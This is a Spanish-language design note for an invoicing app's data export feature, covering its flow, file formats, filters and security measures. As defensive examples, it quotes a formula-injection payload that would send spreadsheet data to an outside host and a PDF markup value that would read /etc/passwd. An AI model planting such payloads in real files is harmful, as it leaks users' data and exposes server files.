# Fase 9 · Exportación de datos: cómo funciona

## Recorrido

1. **Formulario.** `/exportar` es un formulario HTML normal (`method="get"`, `action="/api/exportar"`), con radios y casillas nativos. Funciona sin JavaScript y, como la respuesta es un archivo adjunto, el navegador lo descarga sin salir de la página.
2. **Selección de la tabla.** En `/facturas`, el menú «Exportar» de las acciones en lote es una lista de enlaces a `/api/exportar?formato=…&id=…`.
3. **Proxy de Next.js.** `app/api/exportar/route.ts` traduce los parámetros en español (`lib/exports/query.ts`) a los del API, llama a `GET /v1/exports/invoices` con el token de la sesión (que nunca llega al navegador) y reenvía el archivo con su nombre. Si el API responde 422, redirige al formulario con el aviso y lo que se había elegido.
4. **API.** `services/exports.py` aplica los filtros en SQL, carga los impuestos en una sola consulta, describe los filtros en palabras, genera el archivo con `exports/formats.py` y registra la exportación en la auditoría.

## Formatos

| Formato | Pensado para | Decisiones |
|---|---|---|
| CSV | Abrirlo en Excel en español | `;` como separador y coma decimal (con `,` Excel en español lo abre en una sola columna), fechas dd/mm/aaaa y BOM UTF-8 para que se vean las tildes. |
| Excel | Trabajar con los datos | Importes como números con formato `#,##0.00` y fechas como fechas: se puede sumar y filtrar. Hojas «Facturas», «Impuestos» (una fila por línea de impuesto) e «Información» (filtros y fecha). Cabecera fija y autofiltro. |
| JSON | Otros programas | Fechas ISO 8601. Importes como texto (`"121.00"`), igual que en el API: un número JSON se leería como coma flotante. |
| PDF | Leerlo o enviarlo | A4 horizontal: resumen por moneda, totales por categoría y por proveedor (en euros), detalle con cabecera repetida en cada página y número de página. Avisa si incluye facturas sin confirmar. |

## Seguridad

### Inyección de fórmulas (CSV injection)

Un texto como `=HYPERLINK("http://…?d="&A1;"Pulsa")` en el nombre del proveedor se ejecutaría como fórmula al abrir el archivo. Ese texto puede venir del documento subido, que no controlamos. Puede filtrar datos o, en versiones antiguas de Excel, ejecutar órdenes.

- **CSV:** a todo texto que empiece por `=`, `+`, `-`, `@`, tabulador, retorno o salto de línea se le antepone un apóstrofo (lista de OWASP).
- **Excel:** la celda se guarda como **texto** (`data_type = "s"`, así openpyxl no escribe una fórmula) y con el **prefijo de comilla** nativo (`quotePrefix`). Es lo mismo que escribir `'` delante en Excel: se ve el texto tal cual y nunca se evalúa. Además se quitan los caracteres de control que no admite el XML.
- **Importes:** no se neutralizan. Los genera el sistema a partir de `Decimal`, y un importe negativo (`-12,50`) tiene que seguir siendo un número.

### Etiquetas en el PDF

El `Paragraph` de ReportLab interpreta un pequeño HTML. Un proveedor llamado `<img src="/etc/passwd"/>` haría que el servidor intentara leer ese archivo. Todos los textos se escapan con `xml.sax.saxutils.escape`. Hay una prueba que comprueba que el texto hostil aparece literalmente en el PDF.

### Acceso, límites y auditoría

- **Acceso:** se exporta con la sesión del usuario y RLS, así que una selección con IDs de otra cuenta solo devuelve las facturas propias. Los lectores también pueden exportar: exportar es leer.
- **Límite:** 5.000 facturas por archivo. Se piden 5.001 filas y, si llegan todas, se responde 422 con un mensaje para acotar los filtros. Se evita así una consulta de recuento aparte.
- **Auditoría:** queda registrada cada exportación (`invoices.exported`: formato, número de facturas y filtros), porque los datos salen de la aplicación.
- **Caché:** `Cache-Control: no-store` y `X-Content-Type-Options: nosniff` en la descarga.

## Filtros

- **Fechas:** son de **emisión**, como en el listado. Con un periodo, las facturas sin fecha de emisión quedan fuera; sin periodo, salen al final.
- **Varios valores:** proveedores, categorías y estados admiten varios a la vez (`?category=a&category=b`). En categorías, `none` incluye las facturas sin categoría.
- **Estado por defecto:** «Solo confirmadas». Con «Todas», el PDF avisa de cuántas están sin revisar.
- **Selección:** exporta exactamente lo elegido, sea cual sea su estado.

## Archivos principales

| Archivo | Qué hace |
|---|---|
| `apps/api/app/exports/model.py` | Datos exportables, independientes de la base de datos y del formato. |
| `apps/api/app/exports/formats.py` | Generadores CSV, Excel, JSON y PDF (funciones puras, probadas sin base de datos). |
| `apps/api/app/services/exports.py` | Filtros en SQL, límite, descripción de filtros y auditoría. |
| `apps/api/app/api/routes/exports.py` | `GET /v1/exports/invoices`. |
| `apps/web/src/lib/exports/query.ts` | URL en español ↔ parámetros del API. |
| `apps/web/src/app/api/exportar/route.ts` | Proxy de descarga y vuelta al formulario si hay error. |
| `apps/web/src/app/(app)/exportar/page.tsx` | Formulario. |

## Preguntas típicas de entrevista

- **¿Qué es la inyección de fórmulas y cómo la evitas?** Una celda que empieza por `=`, `+`, `-` o `@` se evalúa como fórmula. Si el texto viene de fuera, puede filtrar datos. Se neutraliza con un apóstrofo en CSV y como texto con prefijo de comilla en Excel. Los números generados por el sistema no se tocan.
- **¿Por qué los importes son texto en JSON y números en Excel?** JSON solo tiene números de coma flotante. En Excel, lo útil es poder sumar, y el formato `0.00` evita errores de presentación. En ambos casos el valor sale de `Decimal`, nunca de `float`.
- **¿Por qué un formulario GET y no JavaScript?** Una descarga es una navegación: el navegador gestiona el archivo, el progreso y los errores de red. Funciona sin hidratar la página y la URL se puede repetir.
- **¿Qué harías con exportaciones muy grandes?** Pasarlas a la cola del worker, guardar el archivo en Storage y avisar cuando esté listo, con una URL firmada de corta duración. Hoy hay un límite de 5.000 facturas por archivo.
